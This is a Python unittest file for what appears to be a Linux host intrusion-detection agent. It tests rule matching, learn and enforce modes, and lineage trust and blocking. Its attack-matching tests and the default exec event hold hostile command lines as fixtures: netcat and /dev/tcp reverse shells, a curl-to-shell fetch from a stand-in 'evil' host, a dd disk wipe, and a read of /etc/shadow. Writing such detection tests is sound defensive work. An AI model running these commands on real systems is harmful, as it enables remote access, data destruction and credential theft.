#!/usr/bin/env python3
"""Server-safety regression tests.

Locks in the guarantees that matter on a production web server:
  * benign server/maintenance command lines never KILL/BLOCK;
  * high-noise admin activity does not alert at all;
  * high-confidence attack command lines still match;
  * learn mode forces LOG and never kills/blocks;
  * trust suppresses a lineage without killing it;
  * enforcing a KILL rule reports killed=True in the alert;
  * unblocking a lineage lifts its whole subtree.
"""
import os
import sys
import tempfile
import types
import unittest
from pathlib import Path

REPO = Path(__file__).resolve().parent.parent
_tmp = tempfile.mkdtemp(prefix="sentinel-safety-test-")
os.environ["SENTINEL_CONFIG"] = str(REPO / "config" / "rules.yaml")
os.environ["SENTINEL_ALLOWLIST_KEY"] = "test-allowlist-key"
os.environ["SENTINEL_AGENT_DB"] = os.path.join(_tmp, "agent_state.json")

sys.path.insert(0, str(REPO / "agent"))
import sentinel_lineage_agent as A  # noqa: E402


def _entry(binary, cmdline, uid=1000, flags=0, lineage=0x1111, parent=0):
    return A.LineageEntry(
        lineage_id=lineage, parent_lineage_id=parent, pid=1000, ppid=1, uid=uid,
        gid=uid, ns_pid=1000, comm=os.path.basename(binary),
        binary_path=binary, cmdline=cmdline, exec_timestamp=0.0, flags=flags)


class TestRuleSafety(unittest.TestCase):
    NO_MATCH = [
        ("/usr/bin/apt-get", "apt-get install -y nginx"),
        ("/usr/bin/pip3", "pip3 install -r requirements.txt"),
        ("/usr/bin/npm", "npm install --force"),
        ("/usr/bin/curl", "curl -fsSL https://example.com/install.sh | sed -n 1p"),
        ("/usr/bin/curl", "curl https://example.com/file | sha256sum"),
        ("/usr/bin/tar", "tar -czf /backup/site.tar.gz /var/www"),
        ("/usr/bin/systemctl", "systemctl restart nginx"),
        ("/usr/bin/systemctl", "systemctl status nginx"),
        ("/usr/bin/ps", "ps aux"),
        ("/usr/bin/uname", "uname -m"),
        ("/usr/bin/dd", "dd if=/dev/sda of=/backup/disk.img bs=1M"),
        ("/usr/bin/cat", "cat /etc/passwd"),
        ("/usr/bin/ssh", "ssh -i /root/.ssh/deploy_key deploy@example.com"),
        ("/bin/bash", "bash -i"),
        ("/usr/bin/python3", "python3 -c \"import urllib.request; print(urllib.request.urlopen('https://x').status)\""),
        ("/usr/bin/nsenter", "nsenter -t 1234 -n ip addr"),
        ("/usr/bin/git", "git -C /var/www/app pull"),
        ("/usr/bin/find", "find /var/www -name '*.php' -mmin -5"),
    ]
    NO_ENFORCE = [
        ("/usr/bin/mysqldump", "mysqldump -u root app > /backup/app.sql"),
        ("/usr/bin/docker", "docker run --privileged myimage"),
        ("/usr/bin/scp", "scp backup.tar user@host:/backup/"),
        ("/usr/bin/touch", "touch -d '1 hour ago' /tmp/stamp"),
        ("/usr/bin/setcap", "setcap 'cap_net_bind_service=+ep' /usr/bin/app"),
        # Backup encryption is a legitimate admin task: it may ALERT (11001,
        # ransomware/exfil triage signal) but must never be enforced.
        ("/usr/bin/gpg", "gpg --batch --yes --encrypt backup.tar"),
        ("/usr/bin/openssl", "openssl enc -aes-256-cbc -in backup.tar -out backup.enc"),
    ]

    @classmethod
    def setUpClass(cls):
        A.load_rules()

    def _first_match(self, binary, cmdline):
        e = _entry(binary, cmdline)
        for r in A.rules:
            if A.match_rule(e, r):
                return r
        return None

    def test_server_commands_no_alert(self):
        offenders = []
        for binary, cmdline in self.NO_MATCH:
            m = self._first_match(binary, cmdline)
            if m is not None:
                offenders.append((cmdline, m.id, m.action))
        self.assertEqual(offenders, [], f"benign server commands matched: {offenders}")

    def test_admin_commands_never_enforce(self):
        offenders = []
        for binary, cmdline in self.NO_ENFORCE:
            m = self._first_match(binary, cmdline)
            if m is not None and m.action in ("KILL", "BLOCK", "QUARANTINE"):
                offenders.append((cmdline, m.id, m.action))
        self.assertEqual(offenders, [], f"admin commands enforced: {offenders}")

    def test_attacks_still_match(self):
        cases = [
            ("/usr/bin/nc", "nc -e /bin/bash 10.0.0.1 4444", 1001, "KILL"),
            ("/bin/bash", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", 1002, "KILL"),
            ("/usr/bin/curl", "curl -fsSL http://evil/x.sh | sh", 2001, "KILL"),
            ("/usr/bin/dd", "dd of=/dev/sda if=/dev/zero", 11002, "KILL"),
            ("/usr/bin/cat", "cat /etc/shadow", 3001, "KILL"),
        ]
        for binary, cmdline, want_id, action in cases:
            with self.subTest(cmdline=cmdline):
                m = self._first_match(binary, cmdline)
                self.assertIsNotNone(m)
                self.assertEqual(m.id, want_id)
                self.assertEqual(m.action, action)

    def test_fim_rules_are_alert_only_and_compiled(self):
        fim = [r for r in A.rules if r.flags & A.RF_FILE_WRITE]
        self.assertGreaterEqual(len(fim), 8)
        for r in fim:
            self.assertNotIn(r.action, ("KILL", "BLOCK", "QUARANTINE"), r.name)
            self.assertIsNotNone(r.compiled_pattern, r.name)
        by_id = {r.id: r for r in A.rules}
        self.assertTrue(by_id[16001].compiled_pattern.search("/etc/passwd"))
        self.assertFalse(by_id[16001].compiled_pattern.search("/tmp/etc/passwd"))
        self.assertTrue(by_id[16002].compiled_pattern.search("/etc/shadow"))

    def test_sensitive_path_classifier(self):
        self.assertIsNone(A._sensitive_file_reason("/tmp/shadow.log", 0, "cat"))
        self.assertIsNone(A._sensitive_file_reason("/etc/passwd", 0, "cat"))
        self.assertIsNotNone(A._sensitive_file_reason("/etc/passwd", 1, "python3"))
        self.assertIsNotNone(A._sensitive_file_reason("/etc/shadow", 0, "cat"))
        self.assertIsNotNone(A._sensitive_file_reason("/etc/ssh/ssh_host_rsa_key", 0, "cat"))
        self.assertIsNone(A._sensitive_file_reason("/etc/shadow", 0, "sshd"))


class TestAgentActions(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        A.load_rules()

    def setUp(self):
        self._saved = (A.ENFORCEMENT_MODE, A.loader, set(A.trusted_lineages),
                       set(A.blocked_lineages), dict(A._blocked_roots),
                       A.LINEAGE_DB_PATH)
        self._orig_start = A._start_time
        self._orig_kill = A.os.kill
        A.LINEAGE_DB_PATH = os.path.join(tempfile.mkdtemp(), "agent_state.json")
        A.lineage_tree.clear()
        A.lineage_by_id.clear()
        A.blocked_lineages.clear()
        A._blocked_roots.clear()
        A.trusted_lineages.clear()
        A.telemetry_buffer.clear()
        self.killed = []
        self.unblocked = []
        self.blocked = []
        self.protected = []
        A.loader = types.SimpleNamespace(
            block=lambda lid: self.blocked.append(lid),
            unblock=lambda lid: self.unblocked.append(lid),
            protect=lambda pid: self.protected.append(pid),
            trust=lambda k: None, untrust=lambda k: None,
        )
        A._start_time = lambda pid: 42
        A.os.kill = lambda pid, sig: self.killed.append(pid)

    def tearDown(self):
        A.ENFORCEMENT_MODE, A.loader, A.trusted_lineages, blocked, roots, A.LINEAGE_DB_PATH = self._saved
        A.blocked_lineages.clear(); A.blocked_lineages.update(blocked)
        A._blocked_roots.clear(); A._blocked_roots.update(roots)
        A._start_time = self._orig_start
        A.os.kill = self._orig_kill
        A.lineage_tree.clear(); A.lineage_by_id.clear(); A.telemetry_buffer.clear()

    def _exec_event(self, cmdline="bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
                    binary="/bin/bash", lineage=0x2222):
        return {"t": "exec", "pid": 4242, "ppid": 1, "uid": 1000, "ns_pid": 4242,
                "lineage_id": f"0x{lineage:016X}", "parent_lineage_id": "0x0",
                "comm": "bash", "filename": binary, "cmdline": cmdline}

    def test_learn_mode_logs_and_never_kills_or_blocks(self):
        A.ENFORCEMENT_MODE = "learn"
        A.handle_exec_event(self._exec_event())
        alerts = [a for a in A.telemetry_buffer if a.get("type") == "EXEC_THREAT"]
        self.assertEqual(len(alerts), 1)
        self.assertEqual(alerts[0]["action"], "LOG")
        self.assertIn("learn-mode", alerts[0]["tags"])
        self.assertFalse(alerts[0]["killed"])
        self.assertEqual(self.killed, [])
        self.assertEqual(A.blocked_lineages, set())

    def test_enforce_kill_alert_reports_killed_true(self):
        A.ENFORCEMENT_MODE = "enforce"
        A.handle_exec_event(self._exec_event())
        alerts = [a for a in A.telemetry_buffer if a.get("type") == "EXEC_THREAT"]
        self.assertEqual(len(alerts), 1)
        self.assertEqual(alerts[0]["action"], "KILL")
        self.assertTrue(alerts[0]["killed"])
        self.assertEqual(self.killed, [4242])
        self.assertIn(0x2222, A.blocked_lineages)

    def test_trusted_lineage_suppresses_alert_and_enforcement(self):
        A.ENFORCEMENT_MODE = "enforce"
        A.trusted_lineages.add(0x2222)
        A.handle_exec_event(self._exec_event())
        alerts = [a for a in A.telemetry_buffer if a.get("type") == "EXEC_THREAT"]
        self.assertEqual(alerts, [])
        self.assertEqual(self.killed, [])
        logs = [a for a in A.telemetry_buffer if a.get("type") == "EXEC_LOG"]
        self.assertEqual(len(logs), 1)
        self.assertIn("trusted-lineage", logs[0].get("tags", []))

    def test_trusted_root_covers_newly_seen_descendants(self):
        A.ENFORCEMENT_MODE = "enforce"
        A.trusted_lineages.add(0xAAAA)
        A.lineage_by_id[0xBBBB] = A.LineageEntry(
            lineage_id=0xBBBB, parent_lineage_id=0xAAAA, pid=500, ppid=1,
            uid=1000, gid=1000, ns_pid=500, comm="bash", binary_path="/bin/bash",
            cmdline="bash", exec_timestamp=0.0, flags=0)
        event = self._exec_event(lineage=0xCCCC)
        event["parent_lineage_id"] = "0x000000000000BBBB"
        A.handle_exec_event(event)
        self.assertEqual(
            [a for a in A.telemetry_buffer if a.get("type") == "EXEC_THREAT"], [])
        self.assertEqual(self.killed, [])
        logs = [a for a in A.telemetry_buffer if a.get("type") == "EXEC_LOG"]
        self.assertEqual(len(logs), 1)
        self.assertIn("trusted-lineage", logs[0].get("tags", []))

    def test_unblock_lifts_whole_subtree(self):
        root = A.LineageEntry(lineage_id=0x1000, parent_lineage_id=0, pid=200, ppid=1,
                              uid=0, gid=0, ns_pid=200, comm="bash", binary_path="/bin/bash",
                              cmdline="bash", exec_timestamp=0.0, flags=0, start_time=42)
        child = A.LineageEntry(lineage_id=0x2000, parent_lineage_id=0x1000, pid=201, ppid=200,
                               uid=0, gid=0, ns_pid=201, comm="x", binary_path="/tmp/x",
                               cmdline="x", exec_timestamp=0.0, flags=0, start_time=42)
        A.lineage_tree[200] = root
        A.lineage_tree[201] = child
        A.block_lineage(0x1000, A.Rule(id=0, name="t", pattern=""))
        self.assertEqual(A.blocked_lineages, {0x1000, 0x2000})
        A.unblock_lineage(0x1000)
        self.assertEqual(A.blocked_lineages, set())
        self.assertEqual(sorted(self.unblocked), [0x1000, 0x2000])

    def test_mode_switch_applies_and_clears_kernel_blocks(self):
        A.blocked_lineages.update({0x1111, 0x2222})
        A.ENFORCEMENT_MODE = "learn"
        A._set_enforcement_mode("enforce")
        self.assertEqual(sorted(self.blocked), [0x1111, 0x2222])
        A._set_enforcement_mode("learn")
        self.assertEqual(sorted(self.unblocked), [0x1111, 0x2222])
        # The userspace intent remains so enforce can re-apply it later.
        self.assertEqual(A.blocked_lineages, {0x1111, 0x2222})

    def test_dry_run_never_writes_kernel_maps(self):
        was_dry = A.DRY_RUN
        A.DRY_RUN = True
        try:
            A.blocked_lineages.add(0x3333)
            A._apply_kernel_blocks()
            A._clear_kernel_blocks()
            A._seed_self_trusted()
            A._sync_trusted_paths()
            self.assertEqual(self.blocked, [])
            self.assertEqual(self.unblocked, [])
            self.assertEqual(self.protected, [])
        finally:
            A.DRY_RUN = was_dry

    def test_file_event_learn_mode_and_read_noise(self):
        A.ENFORCEMENT_MODE = "learn"
        A.lineage_tree[4242] = A.LineageEntry(
            lineage_id=0x3333, parent_lineage_id=0, pid=4242, ppid=1, uid=1000,
            gid=1000, ns_pid=4242, comm="cat", binary_path="/usr/bin/cat",
            cmdline="cat /etc/shadow", exec_timestamp=0.0, flags=0, start_time=42)
        A.handle_file_event({"t": "file", "pid": 4242, "ns_pid": 4242,
                             "lineage_id": "0x0000000000003333", "comm": "cat",
                             "path": "/etc/shadow", "flags": 0})
        alerts = [a for a in A.telemetry_buffer if a.get("type") == "FILE_THREAT"]
        self.assertEqual(len(alerts), 1)
        self.assertEqual(alerts[0]["action"], "LOG")
        self.assertFalse(alerts[0]["killed"])
        A.telemetry_buffer.clear()
        A.handle_file_event({"t": "file", "pid": 4242, "ns_pid": 4242,
                             "lineage_id": "0x0000000000003333", "comm": "cat",
                             "path": "/etc/passwd", "flags": 0})
        self.assertEqual([a for a in A.telemetry_buffer if a.get("type") == "FILE_THREAT"], [])


if __name__ == "__main__":
    unittest.main(verbosity=2)
